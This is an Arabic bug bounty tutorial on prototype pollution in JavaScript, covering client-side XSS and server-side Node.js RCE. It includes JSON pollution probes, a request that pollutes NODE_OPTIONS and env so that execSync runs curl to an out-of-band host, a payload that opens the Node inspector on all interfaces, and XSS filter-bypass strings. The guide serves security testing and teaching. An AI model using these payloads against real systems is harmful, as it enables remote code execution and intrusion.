> 🧭 **Obsidian Navigation**: [[README|🏠 الرئيسية]] / [[06-api-and-modern-web/README|🚀 واجهات API والويب الحديث]] / [[06-api-and-modern-web/04-prototype-pollution/README|📁 04-prototype-pollution]]

---

# 🧬 ثغرة تلويث النموذج الأولي (Prototype Pollution - Client & Server Side RCE)

> **المرحلة**: 06.4 | **الخطورة**: High (Client-Side) / Critical (Server-Side NodeJS) | **متوسط المكافأة**: $2,000 - $10,000

---

## 1. ما هي الثغرة؟ (Bug Definition & Concept)
تعتبر ثغرة **Prototype Pollution** من أخطر الثغرات الخاصة بلغة **JavaScript**.
في JavaScript، ترث جميع الكائنات (Objects) خصائصها من كائن أساسي يُسمى `Object.prototype`.
عندما يقوم التطبيق بدمج كائنات غير موثوقة (Object Recursive Merge / Clone / Extend) بشكل عشوائي:
- يستطيع المهاجم حقن خصائص مثل `__proto__` أو `constructor.prototype`.
- هذه الخاصية المحقونة لا تضاف للكائن الحالي فقط، بل **تتلوث وتنتشر في جميع الكائنات داخل ذاكرة التطبيق بالكامل!**
- **الأثر**:
  - **جانب العميل (Client-Side)**: يؤدي إلى DOM XSS أو تجاوز حمايات الأمان وحالات التحقق.
  - **جانب الخادم (Server-Side NodeJS)**: يؤدي إلى تنفيذ أوامر النظام **Remote Code Execution (RCE)** أو تجاوز المصادقة وسقوط السيرفر (DoS).

---

## 2. الاستطلاع وتحديد الأماكن المعرضة للثغرة (Recon & Discovery)

### أ) أين تبحث في جانب العميل (Client-Side)؟
1. روابط المواقع التي تقبل باراميترات في رابط الـ Hash أو الـ Query لتخصيص الواجهة:
   `https://target.com/#__proto__[polluted]=true`
2. المكتبات الشهيرة التي تحتوي على إصدارات مصابة تاريخياً:
   `lodash` (أقدم من 4.17.12)، `jQuery.extend`، `merge-deep`، `mixin-deep`.

### ب) أين تبحث في جانب الخادم (Server-Side APIs)؟
1. أي نقطة نهاية تقبل طلبات `POST` أو `PUT` بصيغة JSON تحتوي على كائنات متداخلة (Nested JSON):
   - طلبات تعديل الملف الشخصي `/api/user/profile`
   - طلبات الإعدادات والخيارات `/api/settings`
   - واجهات الـ REST API المبنية بـ **Node.js / Express / Fastify**.

---

## 3. كيفية الاكتشاف والاستغلال خطوة بخطوة (Detection & Exploitation Flow)

### الخطوة 1: فحص التلويث الأولي (Detection Probe)
في Burp Repeater، أرسل هذا الكائن في طلب JSON لنقطة النهاية المستهدفة:
```json
{
  "name": "Ahmed",
  "__proto__": {
    "polluted_property": "hacked_by_amar"
  }
}
```
أو عبر مسار الـ Constructor:
```json
{
  "constructor": {
    "prototype": {
      "polluted_property": "hacked_by_amar"
    }
  }
}
```

### الخطوة 2: التحقق من التلويث (Verification)
أرسل طلباً عادياً تماماً لا يحتوي على أي حقول إضافية لنقطة أخرى مثل `GET /api/user/me`:
- إذا عادت الاستجابة تحتوي على الخاصية `polluted_property: "hacked_by_amar"`، فالسيرفر مصاب بتلويث النموذج الأولي!

---

### الخطوة 3: الاستغلال القاتل - من تلويث البرمجة إلى RCE في Node.js!
في خوادم Node.js، تقوم موديولات مثل `child_process.fork()` بتوليد عمليات تشغيل جديدة.
إذا تم تلويث خاصية `NODE_OPTIONS`، يمكنك إجبار محرك Node على تنفيذ ملف خارجي أو أمر من الذاكرة:

```http
POST /api/user/settings HTTP/1.1
Host: target.com
Content-Type: application/json

{
  "__proto__": {
    "NODE_OPTIONS": "--require /proc/self/environ",
    "env": {
      "EVIL": "require('child_process').execSync('curl http://xyz.oastify.com')//"
    }
  }
}
```
أو عبر تلويث الخصائص المنفذة داخل دوال مثل `shell`, `execPath`, `args`:
```json
{
  "__proto__": {
    "shell": "node",
    "NODE_OPTIONS": "--inspect=0.0.0.0:9229"
  }
}
```

---

## 4. ترسانة الحمولات وطرق التجاوز (Payloads & Bypasses)

### حمولات تجاوز فلاتر `__proto__` في جانب العميل (Client-Side XSS):
إذا كان الكود يحظر كلمة `__proto__`:
```
?constructor[prototype][srcdoc]=<script>alert(1)</script>
?__proto__.innerHTML=<img src=x onerror=alert(1)>
#__proto__[url]=javascript:alert(1)
```

### أدوات الفحص التلقائي لـ Prototype Pollution:
- **إضافة Burp Suite**: `Server-Side Prototype Pollution Scanner`.
- **أداة فحص المتصفح**: أداة `PPScan` لفحص ملفات الـ JS آلياً في المتصفح.
